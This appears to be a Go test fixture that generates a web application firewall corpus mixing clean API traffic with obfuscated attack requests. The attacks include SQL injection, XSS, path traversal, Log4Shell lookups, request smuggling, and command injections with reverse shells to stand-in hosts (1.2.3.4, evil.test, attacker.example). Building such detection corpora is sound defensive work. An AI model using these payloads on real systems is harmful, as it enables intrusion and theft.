package main

import (
	"strings"
)

type rawSample struct {
	method   string
	proto    string
	rawURI   string
	remoteIP string
	headers  [][2]string
	cookies  [][2]string
	body     string
	respCode int64
	respHdrs [][2]string
	respBody string
}

// buildCorpus constructs a realistic, deterministic 144-transaction HTTP WAF corpus
// spanning clean REST/HTML traffic and multi-layer obfuscated OWASP Top-10 attacks.
func buildCorpus() []HTTPTransaction {
	templates := []rawSample{
		// 0: Clean REST API GET
		{
			method: "GET", proto: "HTTP/1.1",
			rawURI:   "/api/v2/products?category=electronics&page=3&sort=price_asc",
			remoteIP: "198.18.42.11",
			headers:  [][2]string{{"Host", "shop.example.com"}, {"User-Agent", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)"}, {"Accept", "application/json"}},
			cookies:  [][2]string{{"session_id", "a9f8c72e1b4d6089"}, {"theme", "dark"}},
			respCode: 200,
			respHdrs: [][2]string{{"Content-Type", "application/json"}, {"X-Content-Type-Options", "nosniff"}},
			respBody: `{"items":[{"id":101,"name":"USB-C Hub","price":49.95}],"total":42}`,
		},
		// 1: Clean JSON POST
		{
			method: "POST", proto: "HTTP/2",
			rawURI:   "/api/v2/orders/create?locale=en_US",
			remoteIP: "104.24.19.88",
			headers:  [][2]string{{"Host", "api.example.com"}, {"Content-Type", "application/json"}, {"User-Agent", "ShopClient/3.2.1"}},
			cookies:  [][2]string{{"csrf", "90d1f3a2c4b5"}},
			body:     `{"customer_id":8412,"items":[{"sku":"KB-MECH-01","qty":2}],"notes":"Leave at front desk, thank you!"}`,
			respCode: 201,
			respHdrs: [][2]string{{"Content-Type", "application/json"}},
			respBody: `{"order_id":"ORD-99182","status":"confirmed"}`,
		},
		// 2: Multi-encoded SQLi UNION SELECT with inline comments
		{
			method: "GET", proto: "HTTP/1.1",
			rawURI:   "/search?q=laptop%27%20/*!50000UNION*/%20/*comment*/%20SELECT%20username,password%20FROM%20users--%20&page=1",
			remoteIP: "198.51.100.77",
			headers:  [][2]string{{"Host", "shop.example.com"}, {"User-Agent", "Mozilla/5.0"}},
			cookies:  [][2]string{{"sid", "12345"}},
			respCode: 200,
			respHdrs: [][2]string{{"Content-Type", "text/html"}},
			respBody: "<html><body>Search results</body></html>",
		},
		// 3: SQLi Boolean Tautology & Blind Sleep in POST body
		{
			method: "POST", proto: "HTTP/1.1",
			rawURI:   "/login",
			remoteIP: "45.33.12.91",
			headers:  [][2]string{{"Host", "auth.example.com"}, {"Content-Type", "application/x-www-form-urlencoded"}, {"User-Agent", "curl/8.4.0"}},
			cookies:  [][2]string{{"prefs", "1' OR '1'='1"}},
			body:     "user=admin%27%20AND%20SLEEP(5)%23&pass=anything",
			respCode: 401,
			respHdrs: [][2]string{{"Content-Type", "application/json"}},
			respBody: `{"error":"invalid credentials"}`,
		},
		// 4: Polyglot XSS with IIS %uXXXX unicode + HTML entities + JS escapes
		{
			method: "POST", proto: "HTTP/1.1",
			rawURI:   "/comments/add?post_id=42&ref=%u003cscript%u003ealert(1)%u003c/script%u003e",
			remoteIP: "172.16.4.20",
			headers:  [][2]string{{"Host", "blog.example.com"}, {"Content-Type", "application/x-www-form-urlencoded"}, {"User-Agent", "Mozilla/5.0"}},
			cookies:  [][2]string{{"uid", "771"}},
			body:     "comment=&#x3c;img%20src=x%20&#x6f;nerror=&#97;&#108;&#101;&#114;&#116;(document.cookie)&#x3e;",
			respCode: 200,
			respHdrs: [][2]string{{"Content-Type", "text/html"}},
			respBody: "<p>Comment saved</p>",
		},
		// 5: Windows RCE obfuscated with ^, quotes, and backslashes (defeated by t:cmdLine!)
		{
			method: "POST", proto: "HTTP/1.1",
			rawURI:   "/admin/diagnostics?host=127.0.0.1%26c%5Em%22d.e%27x%5Ee%20/c%20p%5Eo%22w%27e%5Ersh%5Eell%20-enc%20AAAA",
			remoteIP: "203.0.113.44",
			headers:  [][2]string{{"Host", "ops.example.com"}, {"User-Agent", "Mozilla/5.0"}},
			body:     `{"cmd":"c^e\"r't^u\"til -urlcache -f http://evil.test/a.exe"}`,
			respCode: 200,
			respHdrs: [][2]string{{"Content-Type", "text/plain"}},
			respBody: "ok",
		},
		// 6: Unix RCE with $IFS and shell chaining
		{
			method: "GET", proto: "HTTP/1.1",
			rawURI:   "/tools/ping?target=8.8.8.8;cat${IFS}/etc/passwd|nc%20-e%20/bin/sh%201.2.3.4%204444",
			remoteIP: "185.220.101.19",
			headers:  [][2]string{{"Host", "net.example.com"}, {"User-Agent", "Mozilla/5.0"}},
			respCode: 200,
			respHdrs: [][2]string{{"Content-Type", "text/plain"}},
			respBody: "ping output",
		},
		// 7: Double-encoded Path Traversal + LFI
		{
			method: "GET", proto: "HTTP/1.1",
			rawURI:   "/static/download?file=..%252f..%252f..%252fetc%252fpasswd",
			remoteIP: "91.198.174.192",
			headers:  [][2]string{{"Host", "files.example.com"}, {"User-Agent", "Mozilla/5.0"}},
			respCode: 200,
			respHdrs: [][2]string{{"Content-Type", "text/plain"}},
			respBody: "root:x:0:0:root:/root:/bin/bash\n",
		},
		// 8: Log4Shell JNDI & Nested Lookup in Headers
		{
			method: "GET", proto: "HTTP/1.1",
			rawURI:   "/api/v1/health",
			remoteIP: "198.51.100.12",
			headers: [][2]string{
				{"Host", "edge.example.com"},
				{"User-Agent", "${jndi:ldap://attacker.example/exploit}"},
				{"X-Api-Version", "${${lower:j}ndi:${lower:r}mi://10.0.0.1/a}"},
			},
			respCode: 200,
			respHdrs: [][2]string{{"Content-Type", "application/json"}},
			respBody: `{"status":"ok"}`,
		},
		// 9: HTTP Request Smuggling (CL.TE) + CRLF Header Injection
		{
			method: "POST", proto: "HTTP/1.1",
			rawURI:   "/proxy?next=%0d%0aSet-Cookie:%20admin=1",
			remoteIP: "66.249.66.1",
			headers: [][2]string{
				{"Host", "gw.example.com"},
				{"Content-Length", "42"},
				{"Transfer-Encoding", "chunked"},
				{"User-Agent", "Mozilla/5.0"},
			},
			body:     "0\r\n\r\nGET /admin HTTP/1.1\r\nHost: internal\r\n\r\n",
			respCode: 200,
			respHdrs: [][2]string{{"Content-Type", "text/html"}},
			respBody: "<html>ok</html>",
		},
		// 10: PHP Wrapper RFI + Object Injection
		{
			method: "POST", proto: "HTTP/1.1",
			rawURI:   "/index.php?page=php://filter/convert.base64-encode/resource=wp-config.php",
			remoteIP: "198.18.99.2",
			headers:  [][2]string{{"Host", "cms.example.com"}, {"User-Agent", "sqlmap/1.8"}},
			body:     `payload=O:8:"Exploit":1:{s:3:"cmd";s:10:"system(id)";}`,
			respCode: 500,
			respHdrs: [][2]string{{"X-Powered-By", "PHP/8.1.2"}, {"Content-Type", "text/html"}},
			respBody: "Fatal error: Uncaught Error in /var/www/index.php Warning: include(wp-config.php)",
		},
		// 11: Python SSTI / NodeJS Prototype Pollution & RCE
		{
			method: "POST", proto: "HTTP/1.1",
			rawURI:   "/render/template",
			remoteIP: "203.0.113.99",
			headers:  [][2]string{{"Host", "tmpl.example.com"}, {"Content-Type", "application/json"}, {"User-Agent", "Mozilla/5.0"}},
			body:     `{"tpl":"{{''.__class__.__mro__[1].__subclasses__()}}","js":"constructor.constructor('return process')().mainModule.require('child_process')"}`,
			respCode: 200,
			respHdrs: [][2]string{{"Content-Type", "text/html"}},
			respBody: "<div>rendered</div>",
		},
		// 12: Base64-smuggled Unix RCE (caught at PL3!) + SQLi info leak in response
		{
			method: "GET", proto: "HTTP/1.1",
			rawURI:   "/export?token=L2Jpbi9iYXNoIC1pID4mIC9kZXYvdGNwLzEuMi4zLjQvNDQ0NA==",
			remoteIP: "198.18.12.7",
			headers:  [][2]string{{"Host", "reports.example.com"}, {"User-Agent", "Mozilla/5.0"}},
			respCode: 500,
			respHdrs: [][2]string{{"Server", "Apache/2.4.51"}, {"Content-Type", "text/html"}},
			respBody: "You have an error in your SQL syntax; check the manual near 'LIMIT'",
		},
		// 13: Clean GraphQL Query with benign punctuation (false-positive stress test)
		{
			method: "POST", proto: "HTTP/2",
			rawURI:   "/graphql",
			remoteIP: "198.18.200.5",
			headers:  [][2]string{{"Host", "api.example.com"}, {"Content-Type", "application/json"}, {"User-Agent", "ApolloClient/4.0"}},
			body:     `{"operationName":"GetProfile","variables":{"id":"usr_8821","includeOrders":true},"query":"query GetProfile($id: ID!) { user(id: $id) { name email tier } }"}`,
			respCode: 200,
			respHdrs: [][2]string{{"Content-Type", "application/json"}},
			respBody: `{"data":{"user":{"name":"Alice Chen","email":"alice@example.com","tier":"pro"}}}`,
		},
		// 14: Protocol anomaly: GET with Content-Length + bad method variant
		{
			method: "TRACE", proto: "HTTP/0.9",
			rawURI:   "/debug?x=%ZZinvalid&y=hello",
			remoteIP: "198.51.100.200",
			headers:  [][2]string{{"Host", "api.example.com"}, {"Content-Length", "128"}, {"User-Agent", "nikto/2.5"}},
			respCode: 405,
			respHdrs: [][2]string{{"Content-Type", "text/plain"}},
			respBody: "Method Not Allowed",
		},
		// 15: Stacked SQLi + SVG/XSS hybrid in cookies & form fields
		{
			method: "POST", proto: "HTTP/1.1",
			rawURI:   "/profile/update?id=42;DROP%20TABLE%20audit_logs;--",
			remoteIP: "192.0.2.55",
			headers:  [][2]string{{"Host", "app.example.com"}, {"Content-Type", "application/x-www-form-urlencoded"}, {"User-Agent", "Mozilla/5.0"}},
			cookies:  [][2]string{{"bio", "<svg/onload=alert(1)>"}},
			body:     "display_name=Bobby%27;%20SELECT%20@@version--&website=javascript:alert(document.domain)",
			respCode: 200,
			respHdrs: [][2]string{{"Content-Type", "application/json"}},
			respBody: `{"updated":true}`,
		},
	}

	// Expand into 128 deterministic transactions with varied query suffixes, headers,
	// and payload mutations to exercise all rule chains & transform combinations.
	const totalTx = 128
	txs := make([]HTTPTransaction, totalTx)
	var rng uint64 = 0x7a1f3e5c9b2d4081
	nextRand := func() uint64 {
		rng ^= rng << 13
		rng ^= rng >> 7
		rng ^= rng << 17
		return rng
	}

	suffixes := []string{
		"", "&utm_source=cdn&req=1", "&trace_id=9f8e7d", "&v=2&lang=en",
		"&filter=active&limit=25", "&cb=17000001", "&mode=strict", "&fmt=json",
	}
	extraPaths := []string{
		"", "/v2", "/edge", "/tenant-a",
	}

	for i := 0; i < totalTx; i++ {
		tpl := templates[i%len(templates)]
		r := nextRand()
		suf := suffixes[r%uint64(len(suffixes))]
		pfx := extraPaths[(r>>4)%uint64(len(extraPaths))]

		rawURI := pfx + tpl.rawURI
		if len(suf) > 0 {
			if strings.Contains(rawURI, "?") {
				rawURI += suf
			} else {
				rawURI += "?" + suf[1:]
			}
		}

		// Parse URI & query parameters using Go stdlib net/url
		pathPart := rawURI
		queryPart := ""
		if qIdx := strings.IndexByte(rawURI, '?'); qIdx >= 0 {
			pathPart = rawURI[:qIdx]
			queryPart = rawURI[qIdx+1:]
		}

		var decTmp [MaxWorkspaceCap]byte
		decN, _ := tfUrlDecode([]byte(rawURI), decTmp[:], false)
		decodedURI := make([]byte, decN)
		copy(decodedURI, decTmp[:decN])

		var args []KV
		if queryPart != "" {
			pairs := strings.Split(queryPart, "&")
			for _, pair := range pairs {
				if pair == "" {
					continue
				}
				if eq := strings.IndexByte(pair, '='); eq >= 0 {
					args = append(args, KV{Key: []byte(pair[:eq]), Val: []byte(pair[eq+1:])})
				} else {
					args = append(args, KV{Key: []byte(pair), Val: nil})
				}
			}
		}
		// Parse form-urlencoded body args as ModSecurity does in Phase 2
		if len(tpl.body) > 0 && tpl.body[0] != '{' && strings.Contains(tpl.body, "=") {
			pairs := strings.Split(tpl.body, "&")
			for _, pair := range pairs {
				if eq := strings.IndexByte(pair, '='); eq >= 0 {
					args = append(args, KV{Key: []byte(pair[:eq]), Val: []byte(pair[eq+1:])})
				}
			}
		}

		hdrs := make([]KV, len(tpl.headers))
		for j, h := range tpl.headers {
			hdrs[j] = KV{Key: []byte(h[0]), Val: []byte(h[1])}
		}
		cookies := make([]KV, len(tpl.cookies))
		for j, c := range tpl.cookies {
			cookies[j] = KV{Key: []byte(c[0]), Val: []byte(c[1])}
		}
		rhdrs := make([]KV, len(tpl.respHdrs))
		for j, h := range tpl.respHdrs {
			rhdrs[j] = KV{Key: []byte(h[0]), Val: []byte(h[1])}
		}

		txs[i] = HTTPTransaction{
			Method:      []byte(tpl.method),
			Protocol:    []byte(tpl.proto),
			URIRaw:      []byte(rawURI),
			URI:         decodedURI,
			Filename:    []byte(pathPart),
			RemoteAddr:  []byte(tpl.remoteIP),
			Headers:     hdrs,
			Cookies:     cookies,
			Args:        args,
			Body:        []byte(tpl.body),
			RespStatus:  tpl.respCode,
			RespHeaders: rhdrs,
			RespBody:    []byte(tpl.respBody),
		}
	}
	return txs
}
